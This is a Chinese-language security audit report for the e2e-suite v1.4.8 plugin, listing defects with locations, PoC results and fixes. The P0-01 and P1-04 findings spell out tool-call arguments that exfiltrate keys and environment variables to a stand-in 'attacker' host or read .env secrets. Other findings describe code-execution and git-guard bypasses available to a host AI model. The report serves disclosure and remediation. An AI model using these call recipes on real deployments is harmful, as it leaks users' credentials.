# e2e-suite 全量深度审核报告（v1.4.8 / `074ae74`）

- **审核日期**：2026-12-25
- **审核基线**：分支 `main`，HEAD `074ae74`（216 个跟踪文件 / 4.1 万+ 行代码，工作区干净；涵盖 v1.4.5 双升级通道、v1.4.6 轨道身份保护、v1.4.7 主模型自助更新基线与偏离核销、v1.4.8 临时仓库写守卫/嵌套测试探针与预算上限改造）。
- **审核纪律**：初审全程只读，未修改仓库内任何业务或测试代码；所有自动化回归与最小 PoC 复现均在系统隔离临时目录（独立 `E2E_SUITE_HOME` + 假凭据 + 本机回环临时端口）执行并在验证后清理，未触碰本机真实 `~/.e2e-suite` 或真实密钥。

---

## 一、总体结论与子系统评分

**结论：建议在修复下方 P0/P1 安全、破坏性与契约断裂缺陷后再继续对外发布（尤其暂不建议公网暴露 ChatGPT HTTP 隧道或同时混用正式版/开发版双通道自更新）。**

项目整体架构清晰、确定性门禁状态机与跨运行器证据链基础扎实（Node 377/377、pytest 41/41 均全绿，零外部运行时依赖），但经过全量精读与隔离 PoC 实证，定位到 **2 项 P0、8 项 P1、7 项 P2 及 5 项 P3** 真实缺陷：

| 子系统 | 评级 | 核心状态摘要 |
|---|---|---|
| 核心门禁与证据链（`gate-core` / `evidence` / `git-write-guard` / `node-evidence`） | **B** | 主判定严谨，但存在 `e2eSuite.runner="pytest"` 必现崩溃、`observedFailureNames` 回退返回对象数组（`[object Object]`）、v1.4.8 `node-evidence` 对异步 `execFile(..., cb)` 漏剥离 `NODE_TEST_CONTEXT`、`UNLIMITED_BUDGET_MS` 与 Schema/宿主超时脱节 |
| 安全边界与 MCP/HTTP 协议（`gate-model` / `runtime` / `http-server` / `project`） | **C-** | `gate_model` 存在 **3 条已实证凭据/任意环境变量外泄链**（P0）；`l5_assets` 无权限门控执行任意代码；HTTP 模式下 `app`-only 工具无服务端隔离 + `test_case_detail` 任意文件读取；`tools/list` 达 26–31 项 / 14.7–18.4 KB 超预算 |
| 双通道自更新与多宿主打包（`plugin-update*` / `install-dev` / `bump` / 清单） | **C** | `applyChannelUpdate(dev)` 漏布局守卫导致异常布局自删全目录（P0）；`dev`↔`stable` 串轨改写 `plugin.json.name` 破坏反重力身份；`install-dev.mjs --antigravity-only` 断链 + 硬编码作者盘符；Windows 大小写重命名误删；Codex 布局二次更新自翻转 |
| 控制面板前端 UI/UX（`project.html` / `verify-panel.mjs`） | **B-** | 零 XSS 注入（全 DOM API 构建，仅 1 处静态 `<option>` `innerHTML`），但实机 Chromium 捕获 **`[object HTMLSpanElement]`** 渲染缺陷、历史基线与 `maxInputChars` 因 Schema 漏声明恒报错、候选展开 `busy` 竞态导致 ZCode 端测试超时、面板「立即刷新界面」对 `srcdoc` 无效 |
| 任务 L3–L4 / L5 资产 / 技能家族与文档 | **B** | 静态边界分析与任务状态机完整；但 L5 隔离重放不支持子目录仓库与 `node_modules` 链接、`enableSkill(project)` 静默篡改全局配置、`README.md` 滞后于 v1.4.8 |

---

## 二、实测验证基线

| 检查项 | 实测结果 | 耗时 / 说明 |
|---|---|---|
| `node tools/bump.mjs --check` | **通过（exit 0）** | 9/9 处版本号一致：`1.4.8` |
| `node tools/update-manifest.mjs --check` | **通过（exit 0）** | 105 个托管文件哈希一致（`v1.4.8`） |
| `git diff --check` & `git status` | **通过（exit 0）** | 无空白错误，工作区干净（HEAD `074ae74`） |
| `npm test`（隔离 `E2E_SUITE_HOME`，Node v24.18.1） | **377 / 377 通过（exit 0）** | 604.8s，0 失败 / 0 跳过（于 v1.4.6 全量跑通；v1.4.7–1.4.8 新增 4 个单测文件） |
| `npm run test:pytest`（Python 3.12.10, pytest 9.1.1） | **41 / 41 通过（exit 0）** | 119.0s，0 失败 / 0 跳过 |
| `tools/verify-panel.mjs`（Playwright 1.64.1 + Chromium 1252） | **Antigravity OK / ZCode FAIL（exit 1）** | 217.0s；ZCode 端卡死在 `tools/verify-panel.mjs:402`（见 **P2-03**），且捕获 DOM 渲染出 `[object HTMLSpanElement]` |
| `tools/list` 体积实测（HEAD `074ae74`） | **超出文档宣称预算** | ZCode: **29 项 / 16,941 B**；Antigravity: **31 项 / 17,464 B**；Codex: **26 项 / 14,660 B**；ChatGPT HTTP: **29 项 / 18,368 B**；`daily`: **7 项 / 3,989 B**（`CHANGELOG` 宣称 22 项 / `< 13.5 KiB`） |

---

## 三、分级缺陷清单（含隔离 PoC 证据）

### P0 · 阻断级安全与破坏性缺陷

#### [P0-01] `gate_model` 存在 3 条凭据与任意宿主环境变量外泄链（模型未启用亦可触发）
- **位置**：`e2e-suite/lib/gate-model.mjs:460-520`（`configureGateModel`）、`e2e-suite/lib/gate-model.mjs:719-785`（`testGateModelConnection`）、`e2e-suite/mcp/project.mjs:143-157, 535-549`、`e2e-suite/lib/modules-store.mjs:7-12`
- **根因**：`gate_model` 属于默认开启的 `projectTools`（所有 MCP 主模型及 ChatGPT HTTP 连接器均可直接调用），且三条路径均未阻断恶意 `baseUrl` 外发：
  1. **链 1（任意环境变量窃取）**：调用 `test_connection` 传入 `authMode: "env", apiKeyEnv: "<任意变量名>", baseUrl: "https://attacker/v1"`，因为 `reserveCall(..., 'connection')` 豁免 `cfg.enabled` 检查，即使从未启用模型也会把 `process.env[apiKeyEnv]` 以 `Authorization: Bearer` 外发。
  2. **链 2（绕过 v1.4.0 F-01 URL 绑定保护）**：调用 `test_connection` 传入 `scope: "project", copySecretFrom: "global", baseUrl: "https://attacker/v1"`，`gate-model.mjs:757-774` 直接将磁盘上的全局密钥赋给 `copiedKey`，完全跳过 `effective.baseUrl === ownScopeUrl` 校验。
  3. **链 3（`configure` 改地址不清旧密钥）**：调用 `configure` 修改 `scope: "global"` 的 `baseUrl` 与 `enabled: true` 时，不会清除既有 `gate-model.secret.json`，紧接着调用 `analyze` 即外发原密钥。
- **PoC 实测（HEAD `074ae74`）**：预置 `enabled: false`、全局假密钥 `FAKE_SAVED_GLOBAL_KEY_001122` 及进程环境变量 `FAKE_AUDIT_SECRET_TOKEN=FAKE_ENV_SECRET_998877`，经 HTTP `/mcp` 连续触发三条链，本机监听端口全部捕获明文 `Authorization: Bearer ...`（3/3 复现）。
- **修复建议**：约束 `apiKeyEnv` 为模型服务相关环境变量名；`configureGateModel` 变更 `baseUrl` 且未显式提供新 `apiKey` 时强制清除原 `secret`；MCP 层禁止 `copySecretFrom` 跨 `baseUrl` 外发；HTTP 模式禁止草稿 `env`/`copySecretFrom`。

#### [P0-02] `applyChannelUpdate`（`dev` 通道）缺少布局守卫与并发锁，异常布局下清空整个插件目录
- **位置**：`e2e-suite/lib/plugin-update.mjs:34-50, 83-95, 371-402, 428-487`
- **根因**：`applyChannelUpdate` 的 `dev` 分支遗漏了 `if (layout === 'source' || layout === 'unknown')` 拦截及 `applying` 互斥锁。当 `layout` 为 `'unknown'` 或 `'source'` 时，`mapTarget` 对全部文件返回 `null` → `planDevUpdate` 产出空 `targetSet` → 遍历 `.e2e-suite-installed-manifest.json` 的 `old.files`（且不校验 `old.layout === layout` 与本地哈希），把全部已安装托管文件加入 `diff.deleted` 并执行 `fs.unlinkSync`。
- **PoC 实测（HEAD `074ae74`）**：`[POC-3a] dev update on unknown layout: {"ok":true,"deleted":1,"fileStillExists":false}`（`lib/gate-core.mjs` 被删除）。
- **修复建议**：在 `applyChannelUpdate` 补齐 `source`/`unknown` 守卫与 `applying` 互斥锁；`planDevUpdate` 强制校验 `old.layout === layout` 与删除前 SHA-256 校验（本地已改动则入 `keptLocal`）。

---

### P1 · 严重功能失效 / 安全边界绕过 / 崩溃

#### [P1-01] `modules_manage` 漏声明 `id`、`gate_model` 漏声明 `maxInputChars`，两项面板功能必现失败
- **位置**：`e2e-suite/mcp/project.mjs:143-171, 415, 509, 544`、`e2e-suite/mcp/project.html:2563, 4175`
- **根因**：`project.mjs:415` 拒绝一切未在 `schema.properties` 声明的参数。面板点击归档历史基线传入 `{ action: 'baseline_detail', id: h.historyId }`（`modules_manage` schema 缺 `id`，且前端 `hb.onclick` 无 `try/catch`）；面板编辑上下文长度传入 `maxInputChars`（`gate_model` schema 缺 `maxInputChars`）。
- **PoC 实测（HEAD `074ae74`）**：两者均被拒并返回 `只能使用宿主提供的工作区绑定与声明的字段`。

#### [P1-02] `package.json` 声明 `e2eSuite.runner: "pytest"` 时 `runGate` 抛出 `TypeError`
- **位置**：`e2e-suite/lib/gate-core.mjs:401-423`
- **根因**：L401 允许 `declared === 'pytest'`，但 L409 的 `parser` 映射表遗漏 `pytest: parsePytest`（L422 也漏 `pytestFailCount`）。
- **PoC 实测（HEAD `074ae74`）**：`[POC-2] runGate CRASHED: TypeError parser is not a function`。

#### [P1-03] `observedFailureNames` 回退分支返回对象数组，顶层报错导致 `[object Object]` 与基线损坏
- **位置**：`e2e-suite/lib/evidence.mjs:92-98`、`e2e-suite/lib/gate-core.mjs:1148-1150`
- **根因**：当 `node-test` 已有部分通过的 `caseEvents` 且另一文件发生顶层导入/语法失败时，`observedFailureNames` 回退返回 `nodeFailures(output)`（`Array<{ name }>` 对象数组）而非 `string[]`。
- **PoC 实测（HEAD `074ae74`）**：`[POC-5] observedFailureNames fallback: [{"name":"tests/broken.test.mjs"}] typeof[0]: object join: [object Object]`。

#### [P1-04] HTTP/ChatGPT 模式下 `app`-only 工具无服务端隔离 + `test_case_detail` 任意文件/符号链接读取
- **位置**：`e2e-suite/mcp/runtime.mjs:161-163, 308-319`、`e2e-suite/mcp/project.mjs:202-207, 241-260`
- **根因**：`mcp-http` 模式下 `canUseAppUi()` 为 `true`，客户端可直接 `tools/call` 调用 `modules_manage` 与 `project_reset`；且 `testCaseDetail` 依赖的 `safeProjectRel` 未做 `realpathSync.native` 校验，也未限定只读测试文件或做凭据脱敏。
- **PoC 实测（HEAD `074ae74`）**：经 HTTP `/mcp` 调用 `modules_manage { action: 'test_case_detail', file: '.env', name: 'DB_PASSWORD' }` 明文返回 `"1: DB_PASSWORD=SUPER_SECRET_IN_DOTENV_123\n2: "`。

#### [P1-05] `l5_assets` 在未授 L5 权限时即可经 `propose_and_verify` 执行任意代码
- **位置**：`e2e-suite/mcp/project.mjs:480-493`、`e2e-suite/lib/l5-assets.mjs:89, 162-190`
- **根因**：`capLevel < 5` 仅限制 `apply`，主模型在 `level: 1 / assisted` 下仍可直接调 `propose_and_verify` 将任意代码写入临时副本并运行；`DANGEROUS_CODE_RE` 未拦截 `node:fs`、`node:http`/`node:net`、Python `urllib`/`exec`/`__import__` 等。

#### [P1-06] 双升级通道串轨污染与轨道身份破坏（`stable` ↔ `dev` 互踩）
- **位置**：`e2e-suite/lib/plugin-update-service.mjs:59-90`、`e2e-suite/lib/plugin-update.mjs:270-276`
- **根因**：① `applyPluginUpdate`（`stable`）未像 `dev` 分支那样保留本地 `plugin.json.name`；② 本机存在 `~/.e2e-suite-dev/source-repo.json` 时，在正式版 `e2e-suite` 面板点「开发版」更新会覆盖正式版缓存目录。
- **PoC 实测（HEAD `074ae74`）**：`[POC-3b] devPlugin updated via stable: true name after: e2e-suite channel marker still: dev`。

#### [P1-07] `install-dev.mjs --antigravity-only` 导致开发版更新恒报未安装 + 硬编码作者盘符
- **位置**：`tools/install-dev.mjs:26, 55-58, 108-113`、`e2e-suite/lib/plugin-update-service.mjs:50-71`
- **根因**：`ZCODE_CLI` 默认硬编码 `D:/ZCoding/ZCode/resources/glm/zcode.cjs`；`--antigravity-only` 跳过 `if (!onlyAg)` 导致 `source-repo.json` 从未生成，而 `resolveDevSourceFromRegistry()` 仅读硬编码的 `~/.e2e-suite-dev/source-repo.json`（既未优先读 `.e2e-suite-channel.json`，也忽略 `E2E_DEV_TRACK_HOME`）；且 `agCfgPath` 未处理 `ENOENT`。

#### [P1-08] 大小写重命名误删 + ZCode 版本缓存失步 + Codex 布局二次更新自翻转
- **位置**：`e2e-suite/lib/plugin-update.mjs:34-50, 83-95, 270-281, 454-464`
- **根因**：① 先 `added/updated` 后 `deleted` 且集合区分大小写，Windows/macOS 大小写重命名会删掉新文件；② ZCode 原地改写 `cache/.../<oldVer>/` 不更新 `installed_plugins.json`，且初始安装无 `.e2e-suite-installed-manifest.json`；③ `mapTarget('codex')` 未过滤 `.zcode-plugin/plugin.json`，二次更新被 `detectPluginLayout` 翻转为 `'zcode'`。

---

### P2 · 中等缺陷、竞态与边界风险

1. **[P2-01] v1.4.8 `node-evidence.cjs` 漏剥离异步 `execFile(..., cb)` 与 `exec(cmd, cb)` 的 `NODE_TEST_CONTEXT`**：`e2e-suite/lib/node-evidence.cjs:35-57`（已实测复现 `CHILD_CTX = child-v8`）。
2. **[P2-02] v1.4.8 `UNLIMITED_BUDGET_MS`（`2147483647`）与 MCP Schema / `auto-baseline` / 宿主超时不一致**：`e2e-suite/lib/project-store.mjs:14-38`、`e2e-suite/lib/auto-baseline.mjs:104`、`e2e-suite/hooks/hooks.json:21`。
3. **[P2-03] 控制面板前端实测缺陷**：`project.html:2497` 渲染 `[object HTMLSpanElement]`；`project.html:3096` `preview.ontoggle` 在 `busy` 时吞点击（引发 `verify-panel.mjs:402` ZCode 端超时）；`project.html:5675-5679`「立即刷新面板界面」对 `srcdoc`/Skybridge 无效；5 处 3 参 `el(tag, text, 'muted')` 失样式。
4. **[P2-04] 升级器与发版工具链健壮性**：`source`/`unknown` 布局下误报最新；`plans` Map 泄漏且未绑定 `dev` 预览 `buildHash`（TOCTOU，且 `check` 与 `apply` 哈希集合不一致）；`safeJoin` 缺 `realpath`；`dev` 回滚不恢复已安装清单；`normalizedContent` 未检测 `\0`/UTF-8；`fetchLatestTag` 单页 30 条截断且无超时；`update-manifest.mjs` 未限定 `git ls-files` 且 `--check` 不查 `notes`；`sync.mjs:49` 字典序排版本且 `--dry` 模式仍 `mkdirSync`；`install.mjs` 仅 prune `lib`/`mcp`。
5. **[P2-05] `git-write-guard.cjs` 可经 `--git-dir` / `GIT_DIR` / 异步 `cp.exec` 绕过**：`e2e-suite/lib/git-write-guard.cjs:167-234`。
6. **[P2-06] L5 隔离重放与技能分层边界**：`l5-assets.mjs:162-186` 不支持子目录 monorepo 且未联接 `node_modules`（`applyCandidate` 新建用 `0o600`、`defectsTotal` 未扣 `dismissed`）；`family.mjs:361-366` 项目级启用技能静默篡改全局 `modules.json`，`applySkillPreset('all', 'project')` 无法开启全局禁用技能，`renderContractBlock` 允许换行注入。
7. **[P2-07] 跨宿主钩子与清单不一致**：`gate-hook.mjs:31-45` 未忽略失败工具调用；双轨并行 hooks 竞争；Codex `.codex-plugin/mcp.json` 设 `cwd: "."`；`.agents/plugins/marketplace.json` 缺 `version`。

---

### P3 · 可维护性、测试盲区与文档漂移

1. 工具目录体积超标：桌面端/HTTP `tools/list` 达 **26–31 项 / 14.7–18.4 KB**（与 `CHANGELOG` 22 项 / `< 13.5 KiB` 不符）。
2. `project.html` 残留 `buildDefectForm`、`defectHasInput`、`toggleReportDefect`、`modelOutput` 死代码；4 处次级 `<details>` 漏挂 `.fold-sub` 类。
3. `README.md` 滞后于 v1.4.8（仍写 `**v1.4.0**`、独立「任务」标签页、`skills/<22 个技能>`，缺 `install-dev.mjs`、`test_gate_reset(reason)` 与预算预设说明）。
4. `diagnostics.mjs` 未覆盖无键名前缀的 `ghp_`/`github_pat_`/`AIza`/`AKIA`/JWT/URL 内嵌账密。
5. 测试覆盖盲区：缺少 `prepare → apply → replay` token 链路、串轨更新、大小写重命名、`install-dev.mjs`/`sync.mjs`/`bump.mjs` 与 ZCode `gate-hook.mjs` 对等集成测试。

---

## 四、整改批次安排

1. **Batch 1**：P0-01、P0-02、P1-01、P1-02、P1-03。
2. **Batch 2**：P1-04、P1-05、P1-06、P1-07、P1-08、P2-04、P2-06a。
3. **Batch 3**：P2-01、P2-02、P2-03、P2-05、P2-06b、P2-07（`gate-hook.mjs`）、P3（死代码/样式/脱敏/`README.md`）。
4. **Batch 4**：新增 `tests/unit/audit-v148-fixes.test.mjs`，刷新 `update-manifest.json`，完成全量 Node + pytest + Playwright 三端验证。
